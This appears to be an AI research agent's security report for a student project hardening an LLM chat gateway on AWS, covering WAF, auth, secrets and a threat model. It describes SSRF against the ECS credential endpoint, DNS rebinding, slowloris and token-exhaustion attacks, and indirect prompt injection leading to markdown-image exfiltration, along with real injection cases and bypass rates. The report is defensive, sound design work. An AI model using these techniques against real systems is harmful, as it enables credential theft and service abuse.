| 3 | **Redirects off + manual per-hop revalidation**, cap 3 | ~1 h | The #1 bypass of #2. Without it #2 is theatre. | **Do. Inseparable from #2.** |
| 4 | **IP pinning** on the returned `sockaddr` | ~3–4 h Python / ~1–2 h undici | Rebinding, all decimal/octal/hex encodings, bare `0`, `nip.io` | **Do if time. This is the part that reads as graduate-level.** |
| 5 | **Egress SG**: outbound 443/TCP only (drop the default allow-all) | ~10 min | Redis, Postgres, SMTP, SSH, DNS tunnelling, reverse shells. **Not** metadata. | **Do. Free.** |
| 6 | **`llama-server` in a private subnet, no NAT, no IGW route**; ECR/CloudWatch via interface endpoints | ~30 min, **saves money** | The model container cannot reach the internet at all; cleanly separates "the thing that fetches" from "the thing that runs attacker tokens" | **Do. Strongest cheap architectural move.** |
| 7 | Squid egress proxy in its own task | ~1 day | Moves validation out of the vulnerable process — architecturally correct | Only with a spare day; must *also* remove the direct route |
| 8 | AWS Network Firewall + resolved-domain validation | ~½ day + **real hourly cost** | Hardcoded IPs, forged Host headers | **Slide only.** "What we'd do in production." |

**"We know this doesn't work" slide:** a regex/denylist on the URL string · validating the hostname then handing the hostname to the HTTP client · a security group "blocking" `169.254.170.2` · relying on IMDSv2 while on Fargate.

**Capital One (2019) — be careful.** The FBI complaint says only *"A firewall misconfiguration permitted commands to reach and be executed by that server"*, and that one command *"obtained the security credentials"* for a WAF role, with a "Sync Command" used to copy data from 700+ buckets. **The complaint does not say "SSRF" and does not name `169.254.169.254`** — the IMDSv1 reconstruction is the security community's inference. Say it that way; AWS's own "open firewalls, reverse proxies, and SSRF vulnerabilities" framing of IMDSv2 is the citable bridge. [SOURCE for the AWS quote; COMMUNITY for the complaint text]

---

# §4. The AWS layer (condensed — the coordinator deprioritised this, but it is closed)

## WAF
- **Managed rule groups + WCU:** `AWSManagedRulesCommonRuleSet` **700** · `KnownBadInputsRuleSet` **200** · `AmazonIpReputationList` **25** · `AnonymousIpList` **50** · `AdminProtectionRuleSet` **100** · `BotControlRuleSet` **50** (paid). Rate-based statement **2 WCU** base, **+30** per custom aggregation key. Default web ACL capacity **1,500**. [SOURCE]
- **False positives that will bite a chat API:** `SizeRestrictions_BODY` (*"request bodies that are over 8 KB (8,192 bytes)"* → **Block**) · `NoUserAgent_HEADER` · `CrossSiteScripting_BODY` and `GenericRFI_BODY` (a prompt containing `<script>` or an IP-bearing URL legitimately matches) · `GenericLFI_BODY` (`../../`). Fix with per-rule `RuleActionOverrides` → `Count`, **not** the deprecated `ExcludedRules`. [SOURCE]
- **Body inspection limit — commonly misdescribed.** For ALB it is *"the default limit is 8 KB (8,192 bytes), and you can increase the limit up to 64 KB. The setting options are 8 KB, 16 KB, 32 KB, 48 KB, and 64 KB"* via `AssociationConfig`. It is **not** a hard 8 KB. Billed at $0.30/M per extra 16 KB. Oversize handling defaults to **`Continue`** outside the console — and *"the entire web request is sent"* onward, so **WAF is not a body-size enforcement mechanism** unless you add an explicit `Size greater than` + `Oversize handling: Match` + `Block` rule. [SOURCE]
- **Rate-based rule — the precise, commonly-misdescribed facts:** [SOURCE]
  - Evaluation windows **60 / 120 / 300 / 600 s**, default **300**. Minimum limit **10**.
  - *"This setting doesn't determine how often AWS WAF checks the rate… **AWS WAF checks the rate frequently, with timing that's independent of the evaluation window setting.**"* → **the popular "aggregated in 30-second buckets" claim is not in current AWS docs.** The estimator *"gives more importance to more recent requests."*
  - What *is* 30 s is the **mitigation lag**: AWS's comparison table says **"Usually 30-50 seconds. Can be up to several minutes."**
  - *"It's not intended for precise request-rate limiting."* Max 10,000 IPs tracked.
  - Changing settings mid-flight *"resets the rule's rate limiting counts… can pause the rule's rate limiting activities for up to a minute."*
  - **Use `Source IP address` as the key**, not forwarded-IP: your ALB is directly internet-facing, so `X-Forwarded-For` is attacker-controlled. Also note *"All of the request components that you specify in the aggregation key must be present… for the request to be evaluated"* — a missing header means **no rate limiting at all**, which is an evasion path.
- **Pricing** (pricing page as observed 2026-12-09; **the page carries no region selector** — do not assert us-east-1): web ACL **$5.00/mo**, rule **$1.00/mo**, AWS managed rule group **$1.00/mo** each, requests **$0.60/M**, extra WCU $0.20/M per 500 above 1,500, extra body inspection $0.30/M per 16 KB, Bot Control Common $10/mo + $1/M after 10M free, CAPTCHA $0.40/1,000. **No WAF free tier.** Your realistic config ≈ **$11/month**; a 1M-request Artillery run adds **$0.60**. A billing model change lands **2027-02-01** (protected-resource $0.01/hr + request tiers). [SOURCE]
- **Does WAF see or buffer SSE? No.** Response inspection exists only for ATP/ACFP and is *"available only in web ACLs that protect Amazon CloudFront distributions."* With an ALB you have none — WAF cannot see token counts, detect runaway generation, or rate-limit on output volume. **Whether WAF buffers streaming responses: not documented by AWS. Say "not documented", do not guess.** [SOURCE / explicit gap]
- **The real streaming risk is the ALB**: connection idle timeout default **60 s** (`idle_timeout.timeout_seconds`, range 1–4000); *"send at least 1 byte of data before each idle timeout period elapses"*; **"Application Load Balancers do not support HTTP/2 PING frames. These do not reset the connection idle timeout."** So SSE keepalives must be **real bytes** (`: ping\n\n`). Also `client_keep_alive.seconds` default **3600** caps any single stream. Set the gateway's own timeout *above* the ALB's or you get spurious 502s. [SOURCE]
- **Bonus hardening, cheap:** ALB attribute `waf.http2.traffic_inspection_behavior` = `inspect_after_sufficient_data` closes a documented evasion where an attacker **splits a malicious payload across HTTP/2 data frames**. Default is inspect-immediately. Your SSE is a streaming *response*, not a streaming request, so you can set this safely. [SOURCE]

## Auth
- **Cognito is free at your scale.** Lite and Essentials include **10,000 MAU/month**, and the free tier **"does not automatically expire."** Essentials $0.015/MAU above that; **Plus has no free tier**. SAML/OIDC federated users get only **50 MAU** free — relevant if you federate with Northeastern SSO. [SOURCE]
- **Recommended:** shared secret / bearer token checked in the gateway — **$0, ~1–2 h**, and it is the only option that gives you the per-key quota hook you need. Put ALB `authenticate-oidc` on the **UI path only**; protect `/v1/*` with the bearer token.
- **ALB auth + SSE is undocumented and I'd avoid it.** HTTPS listeners only; 15-min client login timeout that *"can't be changed or removed"*; `>11K` of claims returns HTTP 500. **AWS documents nothing about `authenticate-*` and long-lived responses.** The mechanics imply an expired session yields a **302 to the IdP**, which an `EventSource` reconnect surfaces as an opaque stream error. Present the UI/API split as a precaution, explicitly flagged as **DERIVED**, not a documented requirement.

## Secrets
- **Secrets Manager $0.40/secret/month + $0.05/10k calls** vs **Parameter Store Standard: free**. AWS's own guidance: use Secrets Manager for rotation/cross-account, *"Otherwise, use encrypted parameters in Systems Manager Parameter Store."* [SOURCE]
- **DERIVED:** a third-party search-API key **cannot be auto-rotated by Secrets Manager anyway** (no rotation Lambda exists for an arbitrary vendor), so rotation is not a real differentiator. **Parameter Store `SecureString` at $0 is correct here** — and articulating *why* is the trade-off reasoning graders reward.
- **ECS `secrets` injection:** both sources supported. **JSON-key selection is Secrets Manager only** (`…:secret:name:json-key:version-stage:version-id`); the ECS Parameter Store page documents **no JSON-key syntax** — store one value per parameter. Task **execution** role needs `secretsmanager:GetSecretValue` and/or `ssm:GetParameters` (**plural**), plus `kms:Decrypt` for a customer-managed key; `AmazonECSTaskExecutionRolePolicy` does **not** include these. [SOURCE]
- **Gotcha worth a sentence:** *"Sensitive data is injected into your container when the container is initially started. If the secret is subsequently updated or rotated, the container will not receive the updated value automatically."* And they are plain env vars — *"container logs and debugging tools have access to the environment variables."* [SOURCE]

## Abuse / unbounded consumption
- **Correct citation: `LLM06:2026 Unbounded Consumption`** (not LLM10 — that was the 2025 numbering). Also cite **`API4:2023 Unrestricted Resource Consumption`**. OWASP 2026 names the modes: Variable-Length Input Flood and Output Explosion · **Denial of Wallet** · Large-Context Abuse · Reasoning-Loop and Thinking-Token Exhaustion · Sponge examples · Multimodal cost · Model Extraction · Agent-Tool Flooding. Prevention names to quote: *"pre-flight token estimation to reject requests before inference begins"*, **Hard Spending Caps**, **Graceful Degradation**, **Limit Queued Actions and Scale Robustly** — that last one is literally what your gateway already does. [SOURCE]
- **llama-server defaults, verified against the upstream README:** [SOURCE]
  - `-n, --predict, --n-predict N` — *"number of tokens to predict (default: -1, **-1 = infinity**)"*. **Set this. It is your single most important one-flag mitigation.**
  - `-to, --timeout N` — *"server read/write timeout in seconds (**default: 3600**)"*. This is what lets a slowloris hold a slot for an hour.
  - `--slots, --no-slots` — *"expose slots monitoring endpoint (**default: enabled**)"*. **Never expose through the ALB** — it leaks live slot occupancy, which is exactly the feedback an attacker wants. Scrape it internally for your saturation metrics.
  - The README documents **no rate limiting and no per-client concurrency cap** beyond `--parallel`. **That is the architectural justification for your gateway — say it that way.**
- **The four attacks ranked by damage-per-effort** [DERIVED]: (1) **slot-holding via huge `max_tokens`** — one request, invisible to a rate rule, WAF can't see it; (2) **slowloris on the SSE read** — defeats concurrency limits, rate limits *and* idle timeouts simultaneously because every individual signal looks healthy; (3) huge prompts; (4) many concurrent streams (the only one a rate rule catches, and only after the 30–50 s lag).
- **The sharpest line for the Defend writeup:** *WAF counts requests; our cost is slot-seconds. These are not proportional, and the attacker chooses the constant. WAF is a coarse pre-filter, not the quota system.*

## Coexisting with the Artillery load test
- **Use a WAF `Allow` rule at priority 0** matching a secret header. *"A terminating action stops the web ACL evaluation"*; `Allow` and `Block` are terminating, `Count` is not; rules evaluate *"from the lowest numeric priority setting on up."* So the rate rule never evaluates. [SOURCE]
- **But say this out loud:** an `Allow` at priority 0 bypasses **everything after it**, including all managed rule groups. **The test-mode escape hatch is itself an attack surface** — AND it with an `IPSetReferenceStatement` for your egress IP, treat the header as a credential, and disable the rule when not testing. This is a genuinely good Build→Break→Defend talking point.
- **Better for the saturation run itself:** set the rate rule's action to **`Count`**. You get CloudWatch evidence the rule *would* have fired — defensible in the report with a graph — without the rule distorting your throughput curve. Flip to `Block` for the Defend demo. [SOURCE + DERIVED]
- **Also:** a gateway `LOADTEST_MODE` env var (free, instant, no propagation lag) — but it must be settable only by redeploy, never by a request header.
- **Plan around propagation:** *"The propagation time can be from a few seconds to a number of minutes"*, plus the up-to-a-minute counter reset. **Budget 2–3 minutes between a WAF change and a measurement run, and never change WAF config mid-run.** If blocking starts ~40 s into a ramp, that is the documented 30–50 s mitigation lag — **say so pre-emptively**, or it looks like you don't understand the tool.
- **Two Artillery gotchas:** `config.http.timeout` **defaults to 10 seconds** — *"If a response to any request takes longer than 10 seconds, Artillery will abort the request and raise an ETIMEDOUT error."* An LLM stream routinely exceeds that, so every sample becomes a false timeout. And **Artillery's HTTP engine documents no SSE / `text/event-stream` handling**, so a plain `post` step will likely measure **total generation latency, not time-to-first-token**. Either hook the response stream with a custom JS processor, or report total-completion latency and **say explicitly that is what you measured**. Silently conflating them is the kind of thing that costs marks. [SOURCE + DERIVED]

---

# §5. Threat model and what to actually build

## Threat model table

| # | Asset | Threat | Mitigation | Where it sits | Week? |
|---|---|---|---|---|---|
| 1 | User's conversation | **Indirect injection → markdown-image exfil** (`NISTAML.036`, LLM10:2026) | **Do not auto-render remote images**; click-to-load placeholder showing the host; `img-src 'self' data:` as backstop | Browser UI + CSP header | ✅ **~30 min. Do it.** |
| 2 | Browser session | **Mermaid `%%{init}%%` securityLevel override** → stored XSS (CVE-2026-23630) | Strip `%%{init}%%` from model output; pin patched Mermaid; sanitise SVG — **or cut Mermaid** | UI render path | ✅ cut = 0 h |
| 3 | Task IAM credentials | **SSRF to `169.254.170.2` + `$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`** (unauthenticated GET) | **Starve the task role** + deny-by-default allowlist + blocklist on resolved IPs. **No network control exists** | IAM policy + gateway fetcher | ✅ 15 min + 2 h |
| 4 | Internal network | SSRF to private CIDRs, DNS rebinding, redirect chains | RFC 6890 blocklist on the **resolved `sockaddr`**; redirects off + per-hop revalidation; IP pinning | Gateway fetcher | ✅ 3 h (pinning: stretch) |
| 5 | Inference slots | **Slot-holding via unbounded `max_tokens`** (LLM06:2026) | `--n-predict` server cap + gateway clamp `min(client, cap)`; pre-flight token estimate → 413 | llama-server flag + gateway | ✅ **1 line + 1 h** |
| 6 | Inference slots | **Slowloris on the SSE read** — defeats concurrency, rate and idle limits at once | Idle-**write** timeout (abort if client hasn't consumed N bytes in T s) + absolute wall-clock cap; lower `-to` from 3600 | Gateway | ✅ 2 h. **The nastiest one.** |
| 7 | Availability | Volumetric flood | WAF rate-based rule, `Source IP`, window 60 s — **accept 30–50 s lag** | WAF | ✅ 30 min |
| 8 | Availability | **Attacker page that streams text forever** (`NISTAML.066`, observed in the wild) | Byte cap + wall-clock cap on every tool fetch | Gateway fetcher | ✅ 20 min |
| 9 | Model behaviour | Goal hijack via fetched page / upload (ASI01, LLM01:2026) | Plan-Then-Execute or Action-Selector; fixed tool set; tool output never re-plans | Gateway orchestration | ⚠️ 1 day |
| 10 | Search API key | Secret leakage | Parameter Store `SecureString` + ECS `secrets`; scoped execution-role inline policy | Task definition + IAM | ✅ 30 min |
| 11 | Uploaded files | *(owned by the file-upload agent — see their report)* | — | Parser isolation | — |
| 12 | Everything | Classmate finds the load-test bypass header | AND the WAF allow rule with an IP set; disable after testing | WAF | ✅ 15 min |

## Build in a week (ordered by protection ÷ hours)

1. **Set `--n-predict` and lower `-to`.** Two flags. Removes the cheapest attack on the system.
2. **Starve the task role.** 15 minutes, and it is the only control that survives total compromise.
3. **Turn off auto-rendering of remote images; add `img-src 'self' data:`.** ~30 minutes, defeats a class of attack that breached 19 shipped products.
4. **Deny-by-default fetch allowlist + redirects off + RFC 6890 blocklist on resolved IPs + byte/time caps.** ~3 hours, and it is the best demo in the project — a table of 20 payloads, all rejected.
5. **Gateway quotas:** per-identity concurrent-stream cap, token bucket, pre-flight prompt-size rejection, **idle-write timeout** (the slowloris control).
6. **No-NAT private subnet for `llama-server`** + interface endpoints. ~30 minutes, free, and it *saves* NAT cost.
7. **Egress SG, 443 only.** 10 minutes.
8. **WAF**: web ACL + CRS (with `SizeRestrictions_BODY` → Count) + KnownBadInputs + IpReputation + rate rule + priority-0 load-test allow AND'd with an IP set. ~$11/month.

## "Designed, not built" — the slide

- **CaMeL / capability-tracked interpreter** (arXiv 2503.18813) — the strongest published result, and even it reports 77% vs 84% utility and says *"prompt injection attacks are not fully solved."*
- **Dual-LLM / quarantined-LLM** separation — name the known flaw (the quarantined model can still be steered into returning an attacker-chosen value).
- **AWS Network Firewall** with `AWS_ROUTE_53_RESOLVED_DOMAIN` resolved-IP validation.
- **Squid egress proxy** moving validation out of the vulnerable process.
- **Cognito-backed real auth** — free at your scale, but the hours buy less grading credit than the gateway quota work, and ALB auth + SSE is undocumented territory.

## The "we know this doesn't work" slide — and why it earns marks

Nasr et al. is your warrant for all of these: [MEASURED]
- Injection-detection classifiers and "guardrail" products — **12 defenses, near-zero reported ASR, >90% adaptive ASR.**
- Spotlighting / delimiting alone — >50%→<2% **non-adaptive only**; StruQ was bypassed adaptively.
- Instruction-following system-prompt rules ("never follow instructions in documents") — OWASP: *"an attacker who infers the prompt can bypass it."*
- CSP allowlists containing any third-party host — defeated in Salesforce, EchoLeak, Superhuman, CamoLeak, Antigravity.
- URL string regex/denylists — `inet_aton` octal/hex/decimal/bare-`0` forms.
- Validate-hostname-then-pass-hostname-to-the-client — DNS rebinding.
- A security group "blocking" `169.254.170.2` — AWS documents that it cannot.
- Relying on IMDSv2 on Fargate — there is no instance profile to protect.

---

## Declared gaps and failures

- **Section 2 (file upload): not covered by me**, per the coordinator's redirect. I never received my child agent's report and am deliberately not restating findings I did not see or verify.
- **UI sanitisation / DOMPurify: not covered by me** — owned by another agent. My Mermaid and CSP material above is complementary (CVE-level and OWASP-level), not a substitute for theirs.
- `csrc.nist.gov` returned **503 / timeouts** throughout. I worked around it by extracting both NIST PDFs from `nvlpubs.nist.gov` directly and reading the text — so the NIST quotes above are from the documents themselves, not summaries.
- **CamoLeak's CVE number is disputed.** Secondary outlets widely cite CVE-2025-59145, but at least one analysis says the public NVD record for that ID concerns an unrelated npm `color-name` compromise, and **Legit Security's own writeup gives no CVE**. **Cite it as "CamoLeak, Legit Security, CVSS 9.6, fixed 2025-08-14" and omit the CVE**, or verify against NVD first.
- Google's Common Crawl study gives **no total injection count** — only the 32% relative increase. Do not let the report imply a total.
- The exact current path format of the ECS credential endpoint (`/v2/credentials/<guid>`) **could not be confirmed from AWS primary docs** — AWS deliberately tells you to read the env var. Assert the env var, not the path.
- An AWS statement that `169.254.169.254` is unreachable from a Fargate task: **could not confirm from primary sources.**
- WAF behaviour with streaming/chunked **responses**: **not documented by AWS.**
- AWS WAF and Cognito pricing pages **carry no region selector** — attribute figures to "the pricing page as observed 2026-12-09", not to us-east-1.
- Cloudflare Access pricing: **no reliable figure found** (page now says "Contact us").
- OWASP ASI01/ASI02 full definitions and mitigations are in the PDF, not the landing page — I have the ten names (double-confirmed via NIST) but not the per-item mitigation text.

**No AWS CLI or cloud API calls were made. No files were written to the project.** Working artefacts (extracted NIST text, OWASP entry markdown) are under `/private/tmp/claude-501/-Users-yashdeep94-Documents-Northeastern-University-Courses/ddf52470-df19-4375-beb0-770252cae04d/scratchpad/`.